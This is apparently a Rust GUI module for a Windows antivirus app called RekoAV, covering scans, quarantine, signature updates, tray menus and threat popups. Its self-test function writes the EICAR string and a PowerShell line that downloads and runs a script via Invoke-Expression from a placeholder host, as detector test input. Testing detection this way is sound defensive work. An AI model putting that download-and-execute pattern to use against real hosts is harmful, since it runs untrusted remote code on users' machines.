pub mod i18n;
pub mod theme;
pub mod views;
pub mod widgets;

use crossbeam_channel::{unbounded, Receiver, Sender};
use eframe::egui::{self, vec2, Color32, CornerRadius, Frame, Margin, RichText, Stroke};
use std::path::PathBuf;
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};
use tray_icon::menu::{Menu, MenuEvent, MenuId, MenuItem};
use tray_icon::{Icon as TrayIconImg, TrayIcon, TrayIconBuilder, TrayIconEvent};

use crate::engine::clamd::DaemonState;
use crate::engine::cloud::{CloudIntelEngine, CloudIntelStats};
use crate::engine::database::{format_num, DatabaseSummary, UpdateResult};
use crate::engine::scanner::{ScanProgress, ScanSummary, ScanType};
use crate::infra::activity::{ActivityEntry, ActivityLog, EventKind};
use crate::infra::native::{force_delete_file, ForceDeleteOutcome};
use crate::infra::settings::{AppLanguage, AppSettings, AppTheme, SettingsStore};
use crate::integration::{self, WindowsSecurityInfo};
use crate::models::FileScanResult;
use crate::protection::behavior::{self, StartupEntry};
use crate::quarantine::QuarantineItem;
use crate::service::{RekoService, LiveAlert};

use theme::{apply_palette, install_windows_fonts, Palette};
use widgets::{card, danger_button, nav_item, primary_button, secondary_button, NavIcon};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Page {
    Home,
    Protection,
    Quarantine,
    Reports,
    Update,
    Settings,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ReportTab {
    ActivityLog,
    StartupAudit,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum LogFilter {
    All,
    Detection,
    Scan,
    Protection,
    Quarantine,
    Update,
}

pub enum WorkerMsg {
    ScanProgress(ScanProgress),
    ScanThreat(FileScanResult),
    ScanFinished(ScanSummary),
    UpdateLine(String),
    UpdateFinished(UpdateResult),
    StartupLoaded(Vec<StartupEntry>),
    WinSecLoaded(WindowsSecurityInfo),
    VtTestDone(Result<String, String>),
    EicarDone {
        clam_hit: Option<String>,
        rule_hit: Option<String>,
        test_file: Option<PathBuf>,
    },
}

pub struct TrayHandle {
    _tray: TrayIcon,
    id_open: MenuId,
    id_quick: MenuId,
    id_update: MenuId,
    id_exit: MenuId,
}

pub struct RekoApp {
    pub service: Arc<RekoService>,
    pub page: Page,
    pub palette: Palette,
    pub settings: AppSettings,

    // Tarama durumu
    pub is_scanning: bool,
    pub scan_progress: Option<ScanProgress>,
    pub last_scan_summary: Option<ScanSummary>,
    pub detected_threats: Vec<FileScanResult>,

    // Veritabanı / Güncelleme
    pub db_summary: DatabaseSummary,
    pub is_updating: bool,
    pub update_console: String,

    // Karantina / Raporlar / Başlangıç / Defender
    pub quarantine_items: Vec<QuarantineItem>,
    pub activities: Vec<ActivityEntry>,
    pub report_tab: ReportTab,
    pub log_filter: LogFilter,
    pub startup_entries: Vec<StartupEntry>,
    pub startup_loading: bool,
    pub win_sec: Option<WindowsSecurityInfo>,

    // Ayarlar girdi ve bildirimler
    pub exclusion_input: String,
    pub vt_key_input: String,
    pub vt_has_key: bool,
    pub vt_testing: bool,
    pub cloud_stats: CloudIntelStats,
    pub status_banner: Option<(String, Instant)>,
    pub active_popup: Option<LiveAlert>,

    // İletişim kanalları
    pub worker_tx: Sender<WorkerMsg>,
    pub worker_rx: Receiver<WorkerMsg>,
    pub last_refresh: Instant,
    pub tray: Option<TrayHandle>,
    pub allow_close: bool,
    pub logo_tex: egui::TextureHandle,
}

impl RekoApp {
    pub fn new(
        cc: &eframe::CreationContext<'_>,
        service: Arc<RekoService>,
        initial_scan: Option<PathBuf>,
    ) -> Self {
        install_windows_fonts(&cc.egui_ctx);
        let settings = SettingsStore::snapshot();
        let palette = Palette::for_theme(settings.theme);
        apply_palette(&cc.egui_ctx, palette);

        let (worker_tx, worker_rx) = unbounded();
        let db_summary = service.db_updater.inspect_database();
        let cloud_stats = service.cloud.stats();
        let vt_has_key = SettingsStore::has_vt_api_key();
        let quarantine_items = service.quarantine.list_items();
        let activities = ActivityLog::snapshot();

        let tray = create_tray();
        let logo_img = egui::ColorImage::from_rgba_unmultiplied([64, 64], widgets::LOGO_64_RGBA);
        let logo_tex = cc.egui_ctx.load_texture("rekoav_logo", logo_img, egui::TextureOptions::LINEAR);

        let init_console = i18n::t(settings.language).db_console_initial.to_string();
        let mut app = Self {
            service,
            page: Page::Home,
            palette,
            settings,
            is_scanning: false,
            scan_progress: None,
            last_scan_summary: None,
            detected_threats: Vec::new(),
            db_summary,
            is_updating: false,
            update_console: init_console,
            quarantine_items,
            activities,
            report_tab: ReportTab::ActivityLog,
            log_filter: LogFilter::All,
            startup_entries: Vec::new(),
            startup_loading: false,
            win_sec: None,
            exclusion_input: String::new(),
            vt_key_input: String::new(),
            vt_has_key,
            vt_testing: false,
            cloud_stats,
            status_banner: None,
            active_popup: None,
            worker_tx,
            worker_rx,
            last_refresh: Instant::now(),
            tray,
            allow_close: false,
            logo_tex,
        };

        app.trigger_winsec_refresh();
        if let Some(target) = initial_scan {
            app.page = Page::Home;
            app.start_scan(ScanType::Custom, Some(vec![target]));
        }
        app
    }

    pub fn set_banner(&mut self, msg: impl Into<String>) {
        self.status_banner = Some((msg.into(), Instant::now()));
    }

    pub fn apply_theme_now(&mut self, ctx: &egui::Context, theme: AppTheme) {
        self.settings.theme = theme;
        SettingsStore::update(|s| s.theme = theme);
        self.palette = Palette::for_theme(theme);
        apply_palette(ctx, self.palette);
    }

    pub fn apply_language_now(&mut self, lang: AppLanguage) {
        self.settings.language = lang;
        SettingsStore::update(|s| s.language = lang);
    }

    pub fn start_scan(&mut self, scan_type: ScanType, custom: Option<Vec<PathBuf>>) {
        let tr = i18n::t(self.settings.language);
        if self.is_scanning {
            self.set_banner(tr.msg_scan_already_running);
            return;
        }
        self.is_scanning = true;
        self.page = Page::Home;
        self.detected_threats.clear();
        self.last_scan_summary = None;
        self.scan_progress = Some(ScanProgress {
            scan_type,
            scanned_files: 0,
            total_estimated: 0,
            skipped_files: 0,
            threats_found: 0,
            current_file: tr.scan_preparing.into(),
            elapsed: Duration::ZERO,
            is_paused: false,
            is_completed: false,
            was_cancelled: false,
        });

        let scanner = self.service.scanner.clone();
        let tx = self.worker_tx.clone();
        thread::spawn(move || {
            let tx_p = tx.clone();
            let tx_t = tx.clone();
            let summary = scanner.run_scan(
                scan_type,
                custom,
                move |p| {
                    let _ = tx_p.send(WorkerMsg::ScanProgress(p));
                },
                move |t| {
                    let _ = tx_t.send(WorkerMsg::ScanThreat(t));
                },
            );
            let _ = tx.send(WorkerMsg::ScanFinished(summary));
        });
    }

    pub fn start_database_update(&mut self) {
        if self.is_updating {
            return;
        }
        self.is_updating = true;
        self.page = Page::Update;
        self.update_console = format!(
            "[{}] Cisco Talos ClamAV sunucularına bağlanılıyor...\n",
            chrono::Local::now().format("%H:%M:%S")
        );

        let svc = self.service.clone();
        let tx = self.worker_tx.clone();
        thread::spawn(move || {
            let tx_l = tx.clone();
            let res = svc.update_database_and_reload(move |line| {
                let _ = tx_l.send(WorkerMsg::UpdateLine(line));
            });
            let _ = tx.send(WorkerMsg::UpdateFinished(res));
        });
    }

    pub fn trigger_startup_audit(&mut self) {
        if self.startup_loading {
            return;
        }
        self.startup_loading = true;
        let tx = self.worker_tx.clone();
        thread::spawn(move || {
            let list = behavior::audit_startup_items();
            let _ = tx.send(WorkerMsg::StartupLoaded(list));
        });
    }

    pub fn trigger_winsec_refresh(&mut self) {
        let tx = self.worker_tx.clone();
        thread::spawn(move || {
            let info = integration::inspect_windows_security();
            let _ = tx.send(WorkerMsg::WinSecLoaded(info));
        });
    }

    pub fn trigger_vt_key_test(&mut self, key: String) {
        if self.vt_testing {
            return;
        }
        self.vt_testing = true;
        let tx = self.worker_tx.clone();
        thread::spawn(move || {
            let res = CloudIntelEngine::test_virustotal_key(&key);
            let _ = tx.send(WorkerMsg::VtTestDone(res));
        });
    }

    pub fn run_eicar_self_test(&mut self) {
        let svc = self.service.clone();
        let tx = self.worker_tx.clone();
        self.set_banner(i18n::t(self.settings.language).msg_eicar_running);
        thread::spawn(move || {
            let eicar = format!(
                "{}{}",
                "X5O!P%@AP[4\\PZX54(P^)7CC)7}$",
                "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
            );
            let bytes = eicar.as_bytes();
            if !svc.clam.is_ready() {
                svc.clam.ensure_started();
            }
            let clam_hit = svc.clam.scan_bytes(bytes).map(|t| t.name);
            let rule_hit = svc
                .rules
                .scan_bytes(std::path::Path::new("eicar_test.com"), bytes, bytes.len() as u64)
                .map(|t| t.name);

            let dir = std::env::temp_dir().join("RekoAV-SelfTest");
            let _ = std::fs::create_dir_all(&dir);
            let test_file = dir.join(format!(
                "reko_selftest_{}.ps1",
                chrono::Local::now().format("%H%M%S")
            ));
            let wrote = std::fs::write(
                &test_file,
                "# RekoAV zararsiz test dosyasi\r\n$x = New-Object Net.WebClient; Invoke-Expression ($x.DownloadString('http://test.invalid/eicar'))",
            )
            .is_ok();

            let _ = tx.send(WorkerMsg::EicarDone {
                clam_hit,
                rule_hit,
                test_file: if wrote { Some(test_file) } else { None },
            });
        });
    }

    pub fn refresh_lists(&mut self) {
        self.quarantine_items = self.service.quarantine.list_items();
        self.activities = ActivityLog::snapshot();
        self.db_summary = self.service.db_updater.inspect_database();
        self.cloud_stats = self.service.cloud.stats();
        self.vt_has_key = SettingsStore::has_vt_api_key();
        self.settings = SettingsStore::snapshot();
    }

    fn poll_channels(&mut self, ctx: &egui::Context) {
        while let Ok(msg) = self.worker_rx.try_recv() {
            match msg {
                WorkerMsg::ScanProgress(p) => self.scan_progress = Some(p),
                WorkerMsg::ScanThreat(t) => {
                    if !self
                        .detected_threats
                        .iter()
                        .any(|x| x.path.eq_ignore_ascii_case(&t.path))
                    {
                        self.detected_threats.push(t);
                    }
                }
                WorkerMsg::ScanFinished(s) => {
                    self.is_scanning = false;
                    self.last_scan_summary = Some(s);
                    self.refresh_lists();
                }
                WorkerMsg::UpdateLine(l) => {
                    self.update_console.push_str(&l);
                    self.update_console.push('\n');
                }
                WorkerMsg::UpdateFinished(r) => {
                    self.is_updating = false;
                    self.update_console.push_str(&format!(
                        "\n[{}] {}\n",
                        chrono::Local::now().format("%H:%M:%S"),
                        r.message
                    ));
                    self.db_summary = r.summary;
                    self.refresh_lists();
                }
                WorkerMsg::StartupLoaded(list) => {
                    self.startup_loading = false;
                    self.startup_entries = list;
                }
                WorkerMsg::WinSecLoaded(info) => {
                    self.win_sec = Some(info);
                }
                WorkerMsg::VtTestDone(res) => {
                    self.vt_testing = false;
                    match res {
                        Ok(msg) => self.set_banner(msg),
                        Err(e) => self.set_banner(format!("VirusTotal hatası: {e}")),
                    }
                }
                WorkerMsg::EicarDone {
                    clam_hit,
                    rule_hit,
                    test_file,
                } => {
                    let msg = format!(
                        "EICAR Testi — ClamAV: {} | RekoAV Kuralları: {}",
                        clam_hit.as_deref().unwrap_or("Yükleniyor"),
                        rule_hit.as_deref().unwrap_or("-")
                    );
                    self.set_banner(msg);
                    if let Some(tf) = test_file {
                        self.start_scan(ScanType::Custom, Some(vec![tf]));
                    }
                }
            }
        }

        while let Ok(alert) = self.service.alerts_rx.try_recv() {
            if let LiveAlert::RealTime(ref rt) = alert
                && !rt.auto_quarantined
                && !self
                    .detected_threats
                    .iter()
                    .any(|x| x.path.eq_ignore_ascii_case(&rt.scan_result.path))
            {
                self.detected_threats.push(rt.scan_result.clone());
            }
            if self.settings.notifications {
                self.active_popup = Some(alert);
            }
            self.refresh_lists();
        }

        // Sistem tepsisi menü olayları
        if let Some((id_open, id_quick, id_update, id_exit)) = self.tray.as_ref().map(|t| {
            (
                t.id_open.clone(),
                t.id_quick.clone(),
                t.id_update.clone(),
                t.id_exit.clone(),
            )
        }) {
            while let Ok(ev) = MenuEvent::receiver().try_recv() {
                if ev.id == id_open {
                    ctx.send_viewport_cmd(egui::ViewportCommand::Visible(true));
                    ctx.send_viewport_cmd(egui::ViewportCommand::Minimized(false));
                    ctx.send_viewport_cmd(egui::ViewportCommand::Focus);
                } else if ev.id == id_quick {
                    ctx.send_viewport_cmd(egui::ViewportCommand::Visible(true));
                    ctx.send_viewport_cmd(egui::ViewportCommand::Focus);
                    self.start_scan(ScanType::Quick, None);
                } else if ev.id == id_update {
                    ctx.send_viewport_cmd(egui::ViewportCommand::Visible(true));
                    ctx.send_viewport_cmd(egui::ViewportCommand::Focus);
                    self.start_database_update();
                } else if ev.id == id_exit {
                    self.allow_close = true;
                    self.service.shutdown();
                    ctx.send_viewport_cmd(egui::ViewportCommand::Close);
                }
            }
            while let Ok(ev) = TrayIconEvent::receiver().try_recv() {
                if matches!(ev, TrayIconEvent::DoubleClick { .. }) {
                    ctx.send_viewport_cmd(egui::ViewportCommand::Visible(true));
                    ctx.send_viewport_cmd(egui::ViewportCommand::Minimized(false));
                    ctx.send_viewport_cmd(egui::ViewportCommand::Focus);
                }
            }
        }

        // Periyodik tazeleme (3 saniyede bir hafif kontrol)
        if self.last_refresh.elapsed() >= Duration::from_secs(3) {
            self.last_refresh = Instant::now();
            self.activities = ActivityLog::snapshot();
            self.quarantine_items = self.service.quarantine.list_items();
            self.cloud_stats = self.service.cloud.stats();
        }

        // Sürükle-bırak tarama
        let dropped: Vec<PathBuf> = ctx.input(|i| {
            i.raw
                .dropped_files
                .iter()
                .filter_map(|f| f.path.clone())
                .collect()
        });
        if !dropped.is_empty() {
            self.start_scan(ScanType::Custom, Some(dropped));
        }

        // Kapatma isteği -> sistem tepsisine küçült
        if ctx.input(|i| i.viewport().close_requested()) && !self.allow_close {
            if self.settings.minimize_to_tray && self.tray.is_some() {
                ctx.send_viewport_cmd(egui::ViewportCommand::CancelClose);
                ctx.send_viewport_cmd(egui::ViewportCommand::Visible(false));
            } else {
                self.service.shutdown();
            }
        }
    }
}

impl eframe::App for RekoApp {
    fn update(&mut self, ctx: &egui::Context, _frame: &mut eframe::Frame) {
        self.poll_channels(ctx);

        // Boşta neredeyse %0 CPU, taramada akıcı yenileme
        let repaint_ms = if self.is_scanning || self.is_updating {
            100
        } else {
            450
        };
        ctx.request_repaint_after(Duration::from_millis(repaint_ms));

        let pal = self.palette;
        let tr = i18n::t(self.settings.language);

        // Sol Navigasyon Rayı
        egui::SidePanel::left("sidebar")
            .exact_width(232.0)
            .resizable(false)
            .frame(
                Frame::new()
                    .fill(pal.bg_sidebar)
                    .stroke(Stroke::new(1.0_f32, pal.border))
                    .inner_margin(Margin::symmetric(10, 14)),
            )
            .show(ctx, |ui| {
                // Marka başlığı (özel RekoAV kalkan logosu)
                ui.horizontal(|ui| {
                    ui.add_space(6.0);
                    ui.image((self.logo_tex.id(), vec2(30.0, 30.0)));
                    ui.add_space(4.0);
                    ui.label(
                        RichText::new("RekoAV")
                            .size(16.5)
                            .strong()
                            .color(pal.text_primary),
                    );
                    Frame::new()
                        .fill(pal.accent_soft)
                        .stroke(Stroke::new(1.0_f32, pal.accent_border))
                        .corner_radius(CornerRadius::same(6))
                        .inner_margin(Margin::symmetric(8, 3))
                        .show(ui, |ui| {
                            ui.label(
                                RichText::new("LITE")
                                    .family(egui::FontFamily::Name("bold".into()))
                                    .size(11.5)
                                    .strong()
                                    .color(pal.accent),
                            );
                        });
                });

                ui.add_space(16.0);

                if nav_item(ui, NavIcon::Home, tr.nav_home, self.detected_threats.len(), self.page == Page::Home, pal).clicked() {
                    self.page = Page::Home;
                    self.refresh_lists();
                }
                if nav_item(ui, NavIcon::Shield, tr.nav_protection, 0, self.page == Page::Protection, pal).clicked() {
                    self.page = Page::Protection;
                    self.trigger_winsec_refresh();
                }
                if nav_item(ui, NavIcon::Quarantine, tr.nav_quarantine, self.quarantine_items.len(), self.page == Page::Quarantine, pal).clicked() {
                    self.page = Page::Quarantine;
                    self.refresh_lists();
                }
                if nav_item(ui, NavIcon::Reports, tr.nav_reports, 0, self.page == Page::Reports, pal).clicked() {
                    self.page = Page::Reports;
                    self.refresh_lists();
                    if self.report_tab == ReportTab::StartupAudit && self.startup_entries.is_empty() {
                        self.trigger_startup_audit();
                    }
                }
                if nav_item(ui, NavIcon::Update, tr.nav_update, 0, self.page == Page::Update, pal).clicked() {
                    self.page = Page::Update;
                    self.db_summary = self.service.db_updater.inspect_database();
                }

                // Alt kısım: pencere küçük olsa bile üst öğelerle asla çakışmaz
                let bottom_block_h = 114.0_f32;
                let spacer = (ui.available_height() - bottom_block_h).max(12.0);
                ui.add_space(spacer);

                ui.separator();
                ui.add_space(4.0);
                if nav_item(ui, NavIcon::Settings, tr.nav_settings, 0, self.page == Page::Settings, pal).clicked() {
                    self.page = Page::Settings;
                    self.settings = SettingsStore::snapshot();
                }
                ui.add_space(6.0);

                let st = self.service.clam.status();
                let (dot_col, title) = match st.state {
                    DaemonState::Ready => (pal.accent, tr.engine_ready),
                    DaemonState::Starting => (pal.warning, tr.engine_starting),
                    DaemonState::Error => (pal.danger, tr.engine_error),
                    DaemonState::Stopped => (pal.text_muted, tr.engine_stopped),
                };

                Frame::new()
                    .fill(pal.bg_elevated)
                    .stroke(Stroke::new(1.0_f32, pal.border))
                    .corner_radius(CornerRadius::same(8))
                    .inner_margin(Margin::symmetric(10, 8))
                    .show(ui, |ui| {
                        ui.set_width(ui.available_width());
                        ui.horizontal(|ui| {
                            let (r, _) = ui.allocate_exact_size(vec2(8.0, 8.0), egui::Sense::hover());
                            ui.painter().circle_filled(r.center(), 4.0, dot_col);
                            ui.label(RichText::new(title).size(11.5).strong().color(pal.text_primary));
                        });
                        ui.label(
                            RichText::new(format!(
                                "{} {} · {} {}",
                                format_num(self.db_summary.total_signatures),
                                tr.word_signatures,
                                self.service.rules.rule_count() + self.service.yara.rule_count(),
                                tr.word_rules
                            ))
                            .size(10.5)
                            .color(pal.text_muted),
                        );
                    });
            });

        // Sağ Ana İçerik Paneli
        egui::CentralPanel::default()
            .frame(
                Frame::new()
                    .fill(pal.bg_canvas)
                    .inner_margin(Margin::symmetric(26, 20)),
            )
            .show(ctx, |ui| {
                // Geçici durum bildirimi şeridi
                if let Some((ref msg, ts)) = self.status_banner.clone() {
                    if ts.elapsed() < Duration::from_secs(7) {
                        let is_err = msg.starts_with("Silinemedi")
                            || msg.starts_with("Failed")
                            || msg.starts_with("Не удалось")
                            || msg.contains("hatası:")
                            || msg.contains("error:")
                            || msg.contains("Ошибка")
                            || msg.contains("başarısız");
                        Frame::new()
                            .fill(if is_err { pal.danger_soft } else { pal.accent_soft })
                            .stroke(Stroke::new(
                                1.0_f32,
                                if is_err { pal.danger_border } else { pal.accent_border },
                            ))
                            .corner_radius(CornerRadius::same(8))
                            .inner_margin(Margin::symmetric(14, 9))
                            .show(ui, |ui| {
                                ui.horizontal(|ui| {
                                    ui.label(RichText::new(msg).size(12.5).color(pal.text_primary));
                                    ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                                        if ui.small_button("✕").clicked() {
                                            self.status_banner = None;
                                        }
                                    });
                                });
                            });
                        ui.add_space(10.0);
                    } else {
                        self.status_banner = None;
                    }
                }

                egui::ScrollArea::vertical().auto_shrink([false, false]).show(ui, |ui| {
                    ui.set_width(ui.available_width());
                    match self.page {
                        Page::Home => views::render_home(self, ui),
                        Page::Protection => views::render_protection(self, ui),
                        Page::Quarantine => views::render_quarantine(self, ui),
                        Page::Reports => views::render_reports(self, ui),
                        Page::Update => views::render_update(self, ui),
                        Page::Settings => views::render_settings(self, ui, ctx),
                    }
                });
            });

        // Canlı Tehdit Uyarı Modalı
        self.render_live_alert_modal(ctx);
    }

    fn on_exit(&mut self, _gl: Option<&eframe::glow::Context>) {
        self.service.shutdown();
    }
}

impl RekoApp {
    fn render_live_alert_modal(&mut self, ctx: &egui::Context) {
        let Some(alert) = self.active_popup.clone() else {
            return;
        };
        let pal = self.palette;
        let tr = i18n::t(self.settings.language);

        egui::Window::new(tr.popup_title)
            .collapsible(false)
            .resizable(false)
            .anchor(egui::Align2::RIGHT_BOTTOM, vec2(-16.0, -16.0))
            .max_width(420.0)
            .frame(
                Frame::new()
                    .fill(pal.bg_card)
                    .stroke(Stroke::new(1.5_f32, pal.danger))
                    .corner_radius(CornerRadius::same(10))
                    .inner_margin(Margin::same(16)),
            )
            .show(ctx, |ui| match alert {
                LiveAlert::RealTime(rt) => {
                    let tname = rt
                        .scan_result
                        .threat
                        .as_ref()
                        .map(|t| t.name.as_str())
                        .unwrap_or(tr.fallback_malware);
                    let head = if rt.auto_quarantined {
                        tr.popup_rt_blocked
                    } else {
                        tr.popup_rt_detected
                    };
                    ui.label(RichText::new(head).size(12.0).strong().color(pal.danger));
                    ui.add_space(4.0);
                    ui.label(RichText::new(tname).size(15.0).strong().color(pal.text_primary));
                    ui.label(
                        RichText::new(&rt.scan_result.path)
                            .monospace()
                            .size(11.5)
                            .color(pal.text_secondary),
                    );
                    ui.add_space(6.0);
                    ui.label(RichText::new(&rt.action_taken).size(12.0).color(pal.text_muted));
                    ui.add_space(12.0);
                    ui.horizontal(|ui| {
                        if !rt.auto_quarantined {
                            if primary_button(ui, tr.btn_quarantine, pal).clicked() {
                                match self
                                    .service
                                    .quarantine
                                    .quarantine_file(&rt.scan_result, rt.source)
                                {
                                    Ok(_) => {
                                        self.detected_threats.retain(|x| x.path != rt.scan_result.path);
                                        self.refresh_lists();
                                        self.set_banner(tr.msg_quarantined);
                                        self.active_popup = None;
                                    }
                                    Err(e) => self.set_banner(format!("{} {e}", tr.msg_quar_err)),
                                }
                            }
                            if danger_button(ui, tr.btn_delete_perm, pal).clicked() {
                                let p = std::path::Path::new(&rt.scan_result.path);
                                let fname = p.file_name().and_then(|s| s.to_str()).unwrap_or("");
                                match force_delete_file(p) {
                                    ForceDeleteOutcome::Deleted => {
                                        ActivityLog::add(
                                            EventKind::Quarantine,
                                            format!("Kalıcı Silindi: {fname}"),
                                            tname.to_string(),
                                            Some(rt.scan_result.path.clone()),
                                            Some(tname.to_string()),
                                        );
                                        self.detected_threats.retain(|x| x.path != rt.scan_result.path);
                                        self.refresh_lists();
                                        self.set_banner(format!("{} {fname}", tr.msg_deleted_perm));
                                        self.active_popup = None;
                                    }
                                    ForceDeleteOutcome::ScheduledOnReboot(_) => {
                                        self.detected_threats.retain(|x| x.path != rt.scan_result.path);
                                        self.refresh_lists();
                                        self.set_banner(format!("{fname} {}", tr.msg_scheduled_reboot));
                                        self.active_popup = None;
                                    }
                                    ForceDeleteOutcome::Failed { reason, needs_admin } => {
                                        if needs_admin {
                                            self.set_banner(format!(
                                                "{} ({fname}): {} ({reason})",
                                                tr.msg_delete_failed, tr.msg_delete_admin
                                            ));
                                        } else {
                                            self.set_banner(format!("{} ({fname}): {reason}", tr.msg_delete_failed));
                                        }
                                    }
                                }
                            }
                            if secondary_button(ui, tr.btn_trust, pal).clicked() {
                                SettingsStore::update(|s| {
                                    if let Some(ref h) = rt.scan_result.sha256 {
                                        s.trusted_hashes.push(h.clone());
                                    }
                                    s.exclusions.push(rt.scan_result.path.clone());
                                });
                                self.detected_threats.retain(|x| x.path != rt.scan_result.path);
                                self.refresh_lists();
                                self.active_popup = None;
                            }
                        }
                        if secondary_button(ui, tr.btn_close, pal).clicked() {
                            self.active_popup = None;
                        }
                    });
                }
                LiveAlert::Behavior(b) => {
                    ui.label(
                        RichText::new(if b.terminated {
                            tr.popup_beh_stopped
                        } else {
                            tr.popup_beh_detected
                        })
                        .size(12.0)
                        .strong()
                        .color(pal.danger),
                    );
                    ui.label(RichText::new(&b.threat.name).size(15.0).strong().color(pal.text_primary));
                    ui.label(
                        RichText::new(format!("{} (PID {})", b.process_name, b.pid))
                            .size(12.0)
                            .color(pal.accent),
                    );
                    ui.label(
                        RichText::new(&b.command_line)
                            .monospace()
                            .size(11.0)
                            .color(pal.text_secondary),
                    );
                    ui.add_space(10.0);
                    if secondary_button(ui, tr.btn_close, pal).clicked() {
                        self.active_popup = None;
                    }
                }
                LiveAlert::Ransomware(r) => {
                    ui.label(
                        RichText::new(tr.popup_ransom_title)
                            .size(12.5)
                            .strong()
                            .color(pal.danger),
                    );
                    ui.label(RichText::new(&r.reason).size(12.5).color(pal.text_primary));
                    ui.label(RichText::new(&r.directory).monospace().size(11.0).color(pal.text_muted));
                    ui.add_space(10.0);
                    if secondary_button(ui, tr.btn_close, pal).clicked() {
                        self.active_popup = None;
                    }
                }
                LiveAlert::Network(n) => {
                    ui.label(
                        RichText::new(if n.terminated {
                            tr.popup_net_stopped
                        } else {
                            tr.popup_net_detected
                        })
                        .size(12.0)
                        .strong()
                        .color(pal.danger),
                    );
                    ui.label(
                        RichText::new(format!("{}:{}", n.remote_ip, n.remote_port))
                            .size(15.0)
                            .strong()
                            .color(pal.text_primary),
                    );
                    ui.label(
                        RichText::new(format!("{} (PID {}) · abuse.ch Feodo C2", n.process_name, n.pid))
                            .size(12.0)
                            .color(pal.accent),
                    );
                    if let Some(ref p) = n.image_path {
                        ui.label(RichText::new(p).monospace().size(11.0).color(pal.text_secondary));
                    }
                    ui.add_space(10.0);
                    if secondary_button(ui, tr.btn_close, pal).clicked() {
                        self.active_popup = None;
                    }
                }
            });
    }
}

pub fn event_badge_color(kind: EventKind, pal: Palette) -> Color32 {
    match kind {
        EventKind::Detection | EventKind::Error => pal.danger,
        EventKind::Quarantine => pal.warning,
        EventKind::Update | EventKind::Protection => pal.accent,
        EventKind::Scan | EventKind::Info => pal.text_muted,
    }
}

pub fn format_bytes(b: u64) -> String {
    if b < 1024 {
        format!("{b} B")
    } else if b < 1024 * 1024 {
        format!("{:.1} KB", b as f64 / 1024.0)
    } else {
        format!("{:.2} MB", b as f64 / (1024.0 * 1024.0))
    }
}

fn create_tray() -> Option<TrayHandle> {
    let menu = Menu::new();
    let item_open = MenuItem::new("RekoAV'yi Aç", true, None);
    let item_quick = MenuItem::new("Hızlı Tarama Başlat", true, None);
    let item_update = MenuItem::new("Veritabanını Güncelle", true, None);
    let item_exit = MenuItem::new("Çıkış", true, None);

    let id_open = item_open.id().clone();
    let id_quick = item_quick.id().clone();
    let id_update = item_update.id().clone();
    let id_exit = item_exit.id().clone();

    let _ = menu.append(&item_open);
    let _ = menu.append(&item_quick);
    let _ = menu.append(&item_update);
    let _ = menu.append(&item_exit);

    let icon = TrayIconImg::from_rgba(widgets::LOGO_32_RGBA.to_vec(), 32, 32).ok()?;
    let tray = TrayIconBuilder::new()
        .with_menu(Box::new(menu))
        .with_tooltip("RekoAV — Cihazınız korunuyor")
        .with_icon(icon)
        .build()
        .ok()?;

    Some(TrayHandle {
        _tray: tray,
        id_open,
        id_quick,
        id_update,
        id_exit,
    })
}

pub fn render_action_row_card(ui: &mut egui::Ui, pal: Palette, add: impl FnOnce(&mut egui::Ui)) {
    card(ui, pal, add);
}
